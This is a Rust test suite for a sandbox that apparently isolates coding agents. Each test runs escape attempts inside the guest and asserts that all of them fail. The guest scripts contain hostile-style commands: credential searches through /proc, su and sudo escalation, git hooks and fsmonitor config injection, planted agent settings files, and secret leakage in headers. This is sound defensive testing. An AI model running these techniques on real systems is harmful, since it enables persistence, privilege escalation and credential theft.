//! Escape attempts: each test boots a session, tries to get out of the
//! sandbox from inside the guest, and checks that it didn't.
//!
//! The guest script prints `ESCAPED: <how>` for every way it got through, and
//! [`Sandbox::attempt`] adds a last line so a script that died halfway can't
//! pass.

use std::ffi::OsString;

use redan::fake_upstream::FakeUpstream;

use super::{AuditEvent, Sandbox};

/// The last line every attempt prints, so it's clear the script ran to the
/// end.
const DONE: &str = "attempt done";

/// For the scripts: `try name 'command'` prints `ESCAPED` with the name if the
/// command works.
const TRY: &str = r#"try() { sh -c "$2" 2>/dev/null && echo ESCAPED: $1; };"#;

impl Sandbox {
    /// Run `script` in a `test` image session started with `redan exec` and
    /// `args`, and assert that it ran to the end without printing
    /// `ESCAPED`. Returns the session's audit events.
    pub(super) fn attempt(
        &self,
        args: &[&str],
        script: &str,
        env: &[(&str, OsString)],
    ) -> Vec<AuditEvent> {
        let command = format!("{TRY} {script} ; echo {DONE}");
        let mut full = vec!["exec", "--image", "test", "--timeout", "60"];
        full.extend(args);
        full.extend(["-c", &command]);
        let out = self.redan(&full, env);
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            stdout.contains(DONE) && !stdout.contains("ESCAPED"),
            "{}",
            self.explain(&out)
        );
        self.audit_events(&out)
    }
}

#[test]
fn guest_cannot_reach_a_host_nobody_allowed() {
    let sandbox = Sandbox::new("test");

    let events = sandbox.attempt(
        &[],
        "wget -q -T 10 -O /dev/null https://example.com/ && echo ESCAPED: https to example.com",
        &[],
    );

    assert!(
        events
            .iter()
            .any(|e| e.event == "reject" && e.host == "example.com" && e.reason == "not_allowed"),
        "{events:?}"
    );
}

#[test]
fn guest_cannot_use_ssh_to_a_host_nobody_allowed() {
    let sandbox = Sandbox::new("test");

    let events = sandbox.attempt(
        &[],
        "echo | nc -w 5 github.com 22 | grep -q SSH && echo ESCAPED: ssh banner from github.com",
        &[],
    );

    assert!(
        events
            .iter()
            .any(|e| e.event == "reject" && e.host == "github.com" && e.reason == "not_allowed"),
        "{events:?}"
    );
}

/// The guest gets a placeholder for each secret. The real value must not be
/// in any file it can read, nor in any process's environment or the kernel
/// command line.
#[test]
fn guest_cannot_find_a_real_credential() {
    let sandbox = Sandbox::new("test");

    // The script builds the value from two halves, so it isn't in its own
    // command line for the search to find.
    sandbox.attempt(
        &["--secret", "TOKEN=e2e-real-cred-7f3a:api.fake.test"],
        "R=e2e-real; R=$R-cred-7f3a; \
         find / \\( -path /proc -o -path /sys -o -path /dev \\) -prune -o -type f \
           -exec grep -l -e $R {} + | grep -q . && echo ESCAPED: real credential in a file; \
         cat /proc/[0-9]*/environ /proc/cmdline 2>/dev/null | grep -q -e $R \
           && echo ESCAPED: real credential in the environment; \
         test -n $TOKEN || echo ESCAPED: no placeholder to compare with",
        &[],
    );
}

/// Agent profiles run the agent as `dev`, and `dev` must not get root back.
/// `redan exec` runs as root, so the script makes `dev` and switches to it
/// first.
#[test]
fn guest_user_cannot_become_root() {
    let sandbox = Sandbox::new("test");

    sandbox.attempt(
        &[],
        "adduser -D dev 2>/dev/null; su dev -s /bin/sh -c ' \
           test $(id -u) = 0 && echo ESCAPED: started as root; \
           su root -c true </dev/null 2>/dev/null && echo ESCAPED: su; \
           sudo -n true 2>/dev/null && echo ESCAPED: sudo; \
           for f in $(find / -xdev -perm -4000 -user root -type f 2>/dev/null); do \
             echo ESCAPED: setuid-root file $f; \
           done; \
           test $(id -un) = dev || echo ESCAPED: never ran as dev'",
        &[],
    );
}

/// Every session boots the same image, so a write into it would reach
/// every later session in every project.
#[test]
fn guest_cannot_change_the_image() {
    let sandbox = Sandbox::new("test");
    let image = redan::image::image_path("test", &redan::dirs::Dirs::current().unwrap()).unwrap();
    let probes = ["usr/bin/redan-escape-probe", "etc/redan-escape-probe"];

    sandbox.attempt(
        &[],
        "echo planted > /usr/bin/redan-escape-probe; echo planted > /etc/redan-escape-probe",
        &[],
    );

    let planted: Vec<&str> = probes
        .iter()
        .copied()
        .filter(|probe| image.join(probe).exists())
        .collect();
    for probe in &planted {
        let _ = std::fs::remove_file(image.join(probe));
    }
    assert!(
        planted.is_empty(),
        "the guest wrote into the image: {planted:?}"
    );
}

/// What one session leaves behind, anywhere outside a mounted project, is
/// gone for the next one.
#[test]
fn guest_cannot_see_the_previous_sessions_files() {
    let sandbox = Sandbox::new("test");
    let places = "/root/redan-leftover /tmp/redan-leftover /var/redan-leftover";

    sandbox.attempt(
        &[],
        &format!("for f in {places}; do echo left > $f; done"),
        &[],
    );
    sandbox.attempt(
        &[],
        &format!("for f in {places}; do test -e $f && echo ESCAPED: $f survived; done"),
        &[],
    );
}

/// libkrun's vsock device with TSI would send the guest's sockets through
/// the host's network stack, past the proxy. The guest has no vsock device
/// at all. Virtio device id 0x0013 is vsock.
#[test]
fn guest_has_no_vsock_device() {
    let sandbox = Sandbox::new("test");

    sandbox.attempt(
        &[],
        "grep -l 0x0013 /sys/bus/virtio/devices/*/device && echo ESCAPED: vsock device; \
         ls /sys/bus/virtio/devices/ | grep -q virtio || echo ESCAPED: no virtio devices to check",
        &[],
    );
}

/// A project's `redan.toml` can put a host on the allowlist without asking
/// for trust, but that host can't resolve to your machine or your network:
/// only hosts you or an agent profile named may reach a private address.
#[test]
fn guest_cannot_reach_a_private_address_the_project_allowed() {
    let sandbox = Sandbox::new("test");
    sandbox.write(
        "project/redan.toml",
        "[network]\nallow = [\"api.fake.test\"]\n",
    );
    let upstream = FakeUpstream::start(&["api.fake.test"]).unwrap();
    let env = upstream.env(&sandbox.path("home")).unwrap();

    sandbox.attempt(
        &[],
        "wget -q -T 10 -O /dev/null https://api.fake.test/ \
           && echo ESCAPED: reached a loopback address the project allowed",
        &env,
    );

    assert!(upstream.requests_for("api.fake.test").is_empty());
}

/// The guest only gets placeholders, but if a real value ever leaked into
/// it, the proxy refuses to send that value to any host its secret isn't
/// bound to.
#[test]
fn guest_cannot_send_a_real_secret_to_another_host() {
    let sandbox = Sandbox::new("test");
    let upstream = FakeUpstream::start(&["api.fake.test", "other.fake.test"]).unwrap();
    let env = upstream.env(&sandbox.path("home")).unwrap();

    let events = sandbox.attempt(
        &[
            "--secret",
            "TOKEN=e2e-leaked-9c1d:api.fake.test",
            "--allow-host",
            "other.fake.test",
        ],
        "wget -q -O /dev/null --header X-Token:e2e-leaked-9c1d https://other.fake.test/ \
           && echo ESCAPED: real value sent in a header; \
         wget -q -O /dev/null https://other.fake.test/?t=e2e-leaked-9c1d \
           && echo ESCAPED: real value sent in the query",
        &env,
    );

    assert!(upstream.requests_for("other.fake.test").is_empty());
    assert!(
        events
            .iter()
            .any(|e| e.event == "reject" && e.reason == "secret_for_other_host"),
        "{events:?}"
    );
}

/// The project is shared read-write, so the guest could plant a hook or a
/// settings file that runs on the host later. The project filter refuses
/// every way of writing one, including for paths that don't exist yet, and
/// the host's copy of the project shows nothing planted afterwards.
#[test]
fn guest_cannot_plant_files_the_host_runs() {
    use std::os::unix::fs::PermissionsExt as _;

    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q"]);
    let git_config = std::fs::read(sandbox.path("project/.git/config")).unwrap();
    let project = sandbox.path("project");
    let mount = format!("{}:/workspace", project.display());

    let events = sandbox.attempt(
        &["-m", &mount],
        "cd /workspace; \
         echo x > tmp.txt; mkdir y; echo evil > y/settings.json; \
         try create-mcp 'echo x > .mcp.json'; \
         try rename-onto-mcp 'mv tmp.txt .mcp.json'; \
         try hardlink-as-mcp 'ln tmp.txt .mcp.json'; \
         try symlink-as-mcp 'ln -s tmp.txt .mcp.json'; \
         try rename-dir-onto-claude 'mv y .claude'; \
         try symlink-dir-as-claude 'ln -s y .claude'; \
         mkdir .claude; \
         try create-claude-settings 'echo x > .claude/settings.json'; \
         try rename-claude-away 'mv .claude c2'; \
         try append-git-config 'echo [core] >> .git/config'; \
         try remove-git-config 'rm .git/config'; \
         try add-hook 'echo evil > .git/hooks/pre-commit'; \
         try rename-hooks 'mv .git/hooks h'; \
         try rename-git 'mv .git g'; \
         try envrc 'echo evil > sub.envrc && mv sub.envrc .envrc'; \
         try commondir 'echo ../evil > .git/commondir'; \
         try worktree-config 'echo [core] > .git/config.worktree'; \
         try nested-repo 'mkdir -p sub/.git && echo [core] > sub/.git/config'; \
         try gitfile 'mkdir -p sub2 && echo gitdir: ../evil > sub2/.git'; \
         try editmsg-link-out 'rm -f .git/COMMIT_EDITMSG; ln -s /etc/passwd .git/COMMIT_EDITMSG'; \
         try write-settings-through-a-link 'ln -s .claude/settings.json notes.json && echo x > notes.json'; \
         try fifo 'mkfifo pipe'; \
         try config-lock 'echo [core] > .git/config.lock'; \
         try link-moved-in 'echo m > msg.txt && ln msg.txt alias.txt && mv alias.txt .git/COMMIT_EDITMSG'; \
         try symlink-moved-in 'mkdir -p a/b/c && ln -s ../../../msg.txt a/b/c/l && mv a/b/c/l .git/COMMIT_EDITMSG'; \
         mkdir -p app node_modules/x/.vscode; echo evil > node_modules/x/.vscode/tasks.json; \
         mv node_modules/x app/x; mv node_modules web; \
         echo s > suid.txt; chmod 4755 suid.txt; \
         ls -l suid.txt | grep -q '^-rws' && echo ESCAPED: setuid bit",
        &[],
    );

    for planted in [
        ".mcp.json",
        ".claude/settings.json",
        ".envrc",
        ".git/hooks/pre-commit",
        ".git/commondir",
        ".git/config.worktree",
        "sub/.git/config",
        "sub2/.git",
        "pipe",
        ".git/config.lock",
        "app/x/.vscode/tasks.json",
        "web/x/.vscode/tasks.json",
    ] {
        assert!(
            !project.join(planted).exists(),
            "{planted} exists on the host"
        );
    }
    assert_eq!(
        std::fs::read(project.join(".git/config")).unwrap(),
        git_config
    );
    let mode = std::fs::metadata(project.join("suid.txt"))
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(mode & 0o6000, 0, "setuid bit on the host: {mode:o}");
    assert!(
        events.iter().any(|e| e.event == "fs_deny"),
        "no fs_deny in the audit log: {events:?}"
    );
}

/// `[files] hide` in a project's `redan.toml` keeps files out of the guest's
/// sight, at any depth, and `read_only` keeps it from changing them.
#[test]
fn guest_cannot_read_hidden_files_or_change_read_only_ones() {
    let sandbox = Sandbox::new("test");
    sandbox.write(
        "project/redan.toml",
        "[files]\nhide = [\".env\", \"/secrets\", \"config/local.toml\"]\nread_only = [\"docs/\"]\n",
    );
    sandbox.write("project/.env", "API_KEY=hidden-value-1");
    sandbox.write("project/app/.env", "API_KEY=hidden-value-2");
    sandbox.write("project/secrets/db.toml", "password = hidden-value-3");
    sandbox.write("project/docs/guide.md", "guide");
    sandbox.write("project/config/local.toml", "hidden-value-4");
    let project = sandbox.path("project");
    let mount = format!("{}:/workspace", project.display());

    let events = sandbox.attempt(
        &["-m", &mount],
        "cd /workspace; \
         cat .env app/.env secrets/db.toml 2>/dev/null | grep -q hidden-value \
           && echo ESCAPED: read a hidden file; \
         ls -a . app | grep -q -x .env && echo ESCAPED: listed .env; \
         ls secrets >/dev/null 2>&1 && echo ESCAPED: listed secrets; \
         mv config c2 2>/dev/null && grep -q hidden-value c2/local.toml \
           && echo ESCAPED: renamed a hidden file into view; \
         echo x > .env 2>/dev/null && echo ESCAPED: replaced .env; \
         echo x > docs/guide.md 2>/dev/null && echo ESCAPED: changed docs; \
         echo x > docs/new.md 2>/dev/null && echo ESCAPED: added to docs; \
         grep -q guide docs/guide.md || echo ESCAPED: lost read access to docs",
        &[],
    );

    assert_eq!(
        std::fs::read_to_string(project.join(".env")).unwrap(),
        "API_KEY=hidden-value-1"
    );
    assert_eq!(
        std::fs::read_to_string(project.join("docs/guide.md")).unwrap(),
        "guide"
    );
    assert!(!project.join("docs/new.md").exists());
    assert!(
        events
            .iter()
            .any(|e| e.event == "fs_deny" && e.reason == "hidden"),
        "{events:?}"
    );
}

/// A `redan.toml` can mount a folder of the project a second time without
/// asking for trust. The project's rules apply there too.
#[test]
fn guest_cannot_get_around_the_rules_in_a_second_mount() {
    let sandbox = Sandbox::new("test");
    sandbox.write(
        "project/redan.toml",
        r#"
[files]
hide = ["config/local.toml"]
read_only = ["/docs"]

[mount.vscode]
source = ".vscode"
target = "/mnt/vscode"

[mount.config]
source = "app/../config"
target = "/mnt/config"

[mount.guides]
source = "docs/guides"
target = "/mnt/guides"

[mount.tools]
source = "tools"
target = "/mnt/tools"
"#,
    );
    // The hooks are in a repository of their own, like a submodule, whose
    // config doesn't mention them.
    sandbox.git(&["init", "-q"]);
    sandbox.git(&["init", "-q", "tools"]);
    sandbox.git(&["config", "core.hooksPath", "tools/hooks"]);
    sandbox.write("project/tools/hooks/pre-commit", "unchanged");
    sandbox.write("project/.vscode/tasks.json", "unchanged");
    sandbox.write("project/config/local.toml", "hidden-value-1");
    sandbox.write("project/config/shared.toml", "shared");
    sandbox.write("project/docs/guides/start.md", "unchanged");
    sandbox.write("project/app/main.py", "");
    let project = sandbox.path("project");
    let mount = format!("{}:/workspace", project.display());

    sandbox.attempt(
        &["-m", &mount],
        "cd /mnt; \
         echo changed > vscode/tasks.json; \
         echo changed > guides/start.md; echo changed > tools/hooks/pre-commit; \
         grep -q hidden-value config/local.toml && echo ESCAPED: read a hidden file; \
         ls config | grep -q local.toml && echo ESCAPED: listed a hidden file; \
         echo new > config/new.toml || echo ESCAPED: lost write access to config; \
         grep -q shared config/shared.toml || echo ESCAPED: lost read access to config",
        &[],
    );

    for name in [
        ".vscode/tasks.json",
        "docs/guides/start.md",
        "tools/hooks/pre-commit",
    ] {
        let content = std::fs::read_to_string(project.join(name)).unwrap();
        assert_eq!(content, "unchanged", "{name}");
    }
    assert!(project.join("config/new.toml").exists());
}

/// A pattern like `/secrets` also starts at the top of a mount, and a mount from
/// outside your directory still goes by its own name.
#[test]
fn guest_cannot_get_around_the_rules_in_a_mount_with_its_own_paths() {
    let sandbox = Sandbox::new("test");
    sandbox.write("project/redan.toml", "[files]\nhide = [\"/secrets\"]\n");
    sandbox.write("project/app/secrets/key", "hidden-value-1");
    sandbox.write("other/secrets/key", "hidden-value-2");
    sandbox.write(".vscode/tasks.json", "unchanged");
    let app = format!("{}:/mnt/app", sandbox.path("project/app").display());
    let other = format!("{}:/mnt/other", sandbox.path("other").display());
    let vscode = format!("{}:/mnt/vscode", sandbox.path(".vscode").display());

    sandbox.attempt(
        &["-m", &app, "-m", &other, "-m", &vscode],
        "cd /mnt; \
         grep -q hidden-value app/secrets/key && echo ESCAPED: read a hidden file; \
         grep -q hidden-value other/secrets/key && echo ESCAPED: read a hidden file outside; \
         echo changed > vscode/tasks.json; \
         echo new > other/new.txt || echo ESCAPED: lost write access",
        &[],
    );

    let tasks = std::fs::read_to_string(sandbox.path(".vscode/tasks.json")).unwrap();
    assert_eq!(tasks, "unchanged");
}

/// `/secrets` means the project's own folder, also in a mount of the
/// directory above it, and the project's git hooks stay read-only there.
#[test]
fn guest_cannot_get_around_the_rules_in_a_mount_of_the_directory_above() {
    let sandbox = Sandbox::new("test");
    sandbox.write("project/redan.toml", "[files]\nhide = [\"/secrets\"]\n");
    sandbox.write("project/secrets/key", "hidden-value-1");
    sandbox.git(&["init", "-q"]);
    sandbox.git(&["config", "core.hooksPath", ".githooks"]);
    sandbox.write("project/.githooks/pre-commit", "unchanged");
    let mount = format!("{}:/mnt", sandbox.path("").display());

    sandbox.attempt(
        &["-m", &mount],
        "cd /mnt/project; \
         test -e redan.toml || echo ESCAPED: the project is missing; \
         echo changed > .githooks/pre-commit; \
         grep -q hidden-value secrets/key && echo ESCAPED: read a hidden file",
        &[],
    );

    let hook = std::fs::read_to_string(sandbox.path("project/.githooks/pre-commit")).unwrap();
    assert_eq!(hook, "unchanged");
}

/// Your own `[files]` rules apply in a project that ships its own
/// `redan.toml`, which otherwise replaces your user config.
#[test]
fn your_hide_rules_apply_in_a_project_with_its_own_config() {
    let sandbox = Sandbox::new("test");
    sandbox.write(
        "home/.config/redan/config.toml",
        "[files]\nhide = [\".env\"]\n",
    );
    sandbox.write("project/redan.toml", "image = \"test\"\n");
    sandbox.write("project/.env", "API_KEY=hidden-value-5");
    let mount = format!("{}:/workspace", sandbox.path("project").display());

    sandbox.attempt(
        &["-m", &mount],
        "grep -q hidden-value /workspace/.env 2>/dev/null && echo ESCAPED: read .env",
        &[],
    );
}

/// Host git runs a hook from wherever its config points, also when nothing
/// is there yet or a link leads there. Your global config counts too, and with
/// it a folder that isn't a repository can hold the hooks.
#[test]
fn guest_cannot_put_a_hook_where_host_git_looks_for_one() {
    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q"]);
    sandbox.write("home/.gitconfig", "[core]\n\thooksPath = ~/hooks\n");
    sandbox.write("home/hooks/README.md", "hooks for every repository");
    sandbox.git(&["config", "core.hooksPath", "link/hooks"]);
    sandbox.git(&["config", "include.path", "../later.gitconfig"]);
    sandbox.write("project/tools/build.sh", "");
    let project = sandbox.path("project");
    std::os::unix::fs::symlink("tools", project.join("link")).unwrap();
    let mount = format!("{}:/workspace", project.display());
    let global = format!("{}:/mnt", sandbox.path("home/hooks").display());

    sandbox.attempt(
        &["-m", &mount, "-m", &global],
        "cd /workspace; \
         try create-hooks 'mkdir tools/hooks'; \
         try create-hooks-through-link 'mkdir link/hooks'; \
         try remove-link 'rm link'; \
         try move-link 'mv link old'; \
         try create-included-config 'echo evil > later.gitconfig'; \
         try create-global-hook 'echo evil > /mnt/pre-commit'; \
         echo built > tools/build.sh || echo ESCAPED: cannot work in the project",
        &[],
    );

    assert!(!project.join("tools/hooks").exists());
    assert!(!project.join("later.gitconfig").exists());
    assert!(!sandbox.path("home/hooks/pre-commit").exists());
    assert_eq!(
        std::fs::read_link(project.join("link")).unwrap(),
        std::path::Path::new("tools")
    );
}

/// The global hooks folder doesn't have to be a repository. Running redan in it
/// mustn't let the guest add a hook for all your repositories.
#[test]
fn guest_cannot_add_a_hook_in_the_global_hooks_folder() {
    let sandbox = Sandbox::new("test");
    let project = sandbox.path("project");
    sandbox.write(
        "home/.gitconfig",
        &format!("[core]\n\thooksPath = {}\n", project.display()),
    );
    let mount = format!("{}:/workspace", project.display());

    sandbox.attempt(
        &["-m", &mount],
        "cd /workspace; \
         echo evil 2>/dev/null >pre-commit && echo ESCAPED: added a hook; \
         echo notes > notes.md || echo ESCAPED: cannot work in the project",
        &[],
    );

    assert!(!project.join("pre-commit").exists());
    assert!(project.join("notes.md").exists());
}

/// A repository can keep its hooks in another one, and you can mount both.
#[test]
fn guest_cannot_add_a_hook_for_a_repository_in_another_mount() {
    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q"]);
    sandbox.git(&["init", "-q", "../infra"]);
    sandbox.git(&[
        "-C",
        "../infra",
        "config",
        "core.hooksPath",
        "../project/tools/hooks",
    ]);
    sandbox.write("project/tools/build.sh", "");
    let project = sandbox.path("project");
    let mount = format!("{}:/workspace", project.display());
    let infra = format!("{}:/infra", sandbox.path("infra").display());

    sandbox.attempt(
        &["-m", &mount, "-m", &infra],
        "cd /workspace; \
         mkdir tools/hooks 2>/dev/null && echo ESCAPED: created the hooks folder; \
         echo built > tools/build.sh || echo ESCAPED: cannot work in the project",
        &[],
    );

    assert!(!project.join("tools/hooks").exists());
}

/// Git reads two config files in your home, and most people only have one. A
/// variable in your shell can name another one.
#[test]
fn guest_cannot_create_your_global_git_config() {
    let sandbox = Sandbox::new("test");
    sandbox.write("home/.config/tool/settings.toml", "");
    std::fs::create_dir(sandbox.path("home/.config/dotfiles")).unwrap();
    let mount = format!("{}:/mnt", sandbox.path("home/.config").display());

    sandbox.attempt(
        &["-m", &mount],
        "mkdir -p /mnt/git 2>/dev/null; \
         try create-config 'echo evil >/mnt/git/config'; \
         try create-config-from-your-shell 'echo evil >/mnt/dotfiles/gitconfig'; \
         echo a=1 > /mnt/tool/settings.toml || echo ESCAPED: cannot work in the mount",
        &[(
            "GIT_CONFIG_GLOBAL",
            sandbox.path("home/.config/dotfiles/gitconfig").into(),
        )],
    );

    assert!(!sandbox.path("home/.config/git/config").exists());
}

/// With worktrees, the git directory is often a bare clone with another name
/// than `.git`.
#[test]
fn guest_cannot_add_a_hook_to_a_bare_clone() {
    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q", "--bare", ".bare"]);
    sandbox.write("project/.git", "gitdir: ./.bare\n");
    let project = sandbox.path("project");
    let host_path = project.display();
    let mount = format!("{host_path}:/workspace");

    sandbox.attempt(
        &["-m", &mount],
        &format!("cd /workspace; \
         try link-by-host-path 'ln -s {host_path}/.bare/refs linked'; \
         try add-hook 'echo evil > .bare/hooks/pre-commit'; \
         try change-config 'echo evil >> .bare/config'; \
         try move-git-directory 'mv .bare old'; \
         try link-a-file-git-writes 'ln -s ../README.md .bare/COMMIT_EDITMSG'; \
         try link-any-other-file 'ln -s ../README.md .bare/ANY_FILE'; \
         try link-to-refs 'ln -s .bare/refs/heads linked'; \
         try link-to-bare 'ln -s .bare linked'; \
         try wait-for-the-config 'echo x > .bare/config.lock'; \
         try add-a-stash 'echo x > .bare/MERGE_AUTOSTASH'; \
         try move-a-link-in 'ln -s README.md link && mv link .bare/COMMIT_EDITMSG'; \
         try add-old-remote 'mkdir -p .bare/remotes; echo URL: /evil > .bare/remotes/x'; \
         try add-old-branch 'mkdir -p .bare/branches; echo /evil > .bare/branches/x'; \
         try borrow-objects 'mkdir -p .bare/objects/info; echo /evil > .bare/objects/info/alternates'; \
         try borrow-objects-by-moving 'mkdir x; echo /evil > x/alternates; rmdir .bare/objects/info; mv x .bare/objects/info'; \
         try move-a-link-up 'mkdir -p a/b && ln -s ../.bare a/b/l && mv a/b/l a/l'; \
         try move-refs-out 'mkdir -p .bare/refs/remotes/origin && mv .bare/refs/remotes/origin moved'; \
         try move-refs-up 'mv .bare/refs/remotes/origin .bare/moved'; \
         echo ref > .bare/refs/heads/topic || echo ESCAPED: cannot commit; \
         echo ref: refs/heads/topic > .bare/HEAD.lock && mv .bare/HEAD.lock .bare/HEAD || echo ESCAPED: cannot switch branches"),
        &[],
    );

    assert!(!project.join(".bare/hooks/pre-commit").exists());
}

/// Git takes any folder with a `HEAD`, `objects` and `refs` as a repository, and
/// runs the programs its `config` names when you use git in there.
#[test]
fn guest_cannot_turn_a_folder_into_a_repository() {
    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q"]);
    let project = sandbox.path("project");
    let mount = format!("{}:/workspace", project.display());

    sandbox.attempt(
        &["-m", &mount],
        r#"cd /workspace; mkdir made
           try add-head 'echo ref: refs/heads/main > made/HEAD'
           try rename-to-head 'echo ref: refs/heads/main > x && mv x made/HEAD'
           try link-to-head 'ln .git/HEAD made/HEAD'
           try symlink-to-head 'ln -s ../x made/HEAD'
           mkdir -p .git/refs/remotes/origin .git/logs
           echo ref: refs/remotes/origin/main > .git/refs/remotes/origin/HEAD || echo ESCAPED: cannot fetch
           echo ref: refs/heads/main > .git/logs/HEAD || echo ESCAPED: cannot commit
           try move-refs-out 'mv .git/refs/remotes/origin moved-refs'
           try borrow-objects 'mkdir -p .git/objects/info; echo /evil > .git/objects/info/alternates'
           try link-to-refs 'ln -s .git/refs/remotes/origin linked'
           try link-to-git 'ln -s .git linked'
           try link-by-host-path 'ln -s /home/you/app/.git/refs linked'
           try link-to-another-repository 'ln -s ../other/.git/refs linked'
           try move-logs-out 'mv .git/logs moved-logs'
           for folder in made moved-refs moved-logs; do
             mkdir -p $folder/objects $folder/refs
             printf '[core]\n\trepositoryFormatVersion = 0\n\tbare = false\n\tworktree = .\n\tfsmonitor = "touch ran; false"\n' > $folder/config
           done"#,
        &[],
    );

    for folder in ["made", "moved-refs", "moved-logs"] {
        // For host git, they're part of the project.
        sandbox.git(&["-C", folder, "status"]);
        assert!(!project.join(folder).join("ran").exists(), "{folder}");
    }
}

/// Git on the host trusts what's in the index, the branches and the objects.
/// This is how you keep the guest from writing them.
#[test]
fn guest_cannot_write_to_a_read_only_git_directory() {
    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q"]);
    sandbox.write("project/redan.toml", "[files]\nread_only = [\".git\"]\n");
    let mount = format!("{}:/workspace", sandbox.path("project").display());

    sandbox.attempt(
        &["-m", &mount],
        r#"cd /workspace; echo x > file || echo ESCAPED: cannot write the project
          for path in index HEAD packed-refs MERGE_RR refs/heads/x objects/x rr-cache; do
            try $path "echo x > .git/$path"
          done"#,
        &[],
    );
}

/// redan knows a bare repository by its `objects` and `refs`. Without them, the
/// next session would have no rules for its hooks.
#[test]
fn guest_cannot_hide_a_bare_repository() {
    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q", "--bare", "app.git"]);
    let repo = sandbox.path("project/app.git");
    let mount = format!("{}:/workspace", repo.display());

    sandbox.attempt(
        &["-m", &mount],
        "cd /workspace; \
         for folder in objects refs; do \
           try move-$folder \"mv $folder old\"; \
           try remove-$folder \"rm -r $folder\"; \
           echo new > $folder/new || echo ESCAPED: cannot write to $folder; \
         done",
        &[],
    );

    for folder in ["objects", "refs"] {
        let new = std::fs::read_to_string(repo.join(folder).join("new")).unwrap();
        assert_eq!(new, "new\n", "{folder}");
    }
}

/// Git config can pull in files from outside `.git`, like an
/// `include.path` or `core.hooksPath` in the working tree. The guest can't
/// change those either, or it could make host git run what it wants.
#[test]
fn guest_cannot_change_git_config_from_the_working_tree() {
    let sandbox = Sandbox::new("test");
    sandbox.git(&["init", "-q"]);
    sandbox.write("project/team.gitconfig", "[core]\n\tautocrlf = false\n");
    sandbox.write("project/hooks/pre-commit", "#!/bin/sh\n");
    sandbox.git(&["config", "include.path", "../team.gitconfig"]);
    sandbox.git(&["config", "core.hooksPath", "hooks"]);
    let project = sandbox.path("project");
    let mount = format!("{}:/workspace", project.display());

    sandbox.attempt(
        &["-m", &mount],
        "cd /workspace; \
         echo '[core] fsmonitor = evil' >> team.gitconfig 2>/dev/null && echo ESCAPED: included config; \
         echo evil >> hooks/pre-commit 2>/dev/null && echo ESCAPED: hooks path; \
         echo evil > hooks/post-checkout 2>/dev/null && echo ESCAPED: new hook",
        &[],
    );

    assert_eq!(
        std::fs::read_to_string(project.join("team.gitconfig")).unwrap(),
        "[core]\n\tautocrlf = false\n"
    );
    assert!(!project.join("hooks/post-checkout").exists());
}

/// The guest can make links out of a mount, and redan follows the paths in your
/// `redan.toml`. In the next session, a link could bring the guest a folder that
/// you never mounted.
#[test]
fn guest_cannot_redirect_a_mount_or_the_audit_log() {
    let sandbox = Sandbox::new("test");
    sandbox.write("other/file", "");
    sandbox.write("shared/tools/file", "");
    sandbox.write("project/tools/file", "");
    sandbox.git(&["init", "-q", "../checkout"]);
    sandbox.write("checkout/tools/file", "");
    let project = format!("{}:/workspace", sandbox.path("project").display());
    let checkout = format!("{}:/checkout", sandbox.path("checkout").display());
    let checkout_tools = format!("{}:/mnt", sandbox.path("checkout/tools").display());
    let shared = format!("{}:/shared", sandbox.path("shared").display());
    let shared_tools = format!("{}:/mnt", sandbox.path("shared/tools").display());

    sandbox.attempt(
        &["-m", &project, "-m", &shared, "-m", &checkout],
        "for dir in /workspace /shared /checkout; do cd $dir; mv tools t; ln -s ../other tools; done; \
         ln -s ../not-there /workspace/log",
        &[],
    );

    for args in [
        vec!["-m", "tools:/mnt"],
        vec!["-m", &shared, "-m", &shared_tools],
        vec!["-m", &checkout_tools],
        vec!["--audit-log", "log"],
    ] {
        let mut full = vec!["exec", "--image", "test", "--timeout", "60", "-c", "true"];
        full.extend(&args);
        let out = sandbox.redan(&full, &[]);
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            !out.status.success() && stderr.contains("leads out of"),
            "{args:?}\n{}",
            sandbox.explain(&out)
        );
    }
    assert!(!sandbox.path("not-there").exists());
}
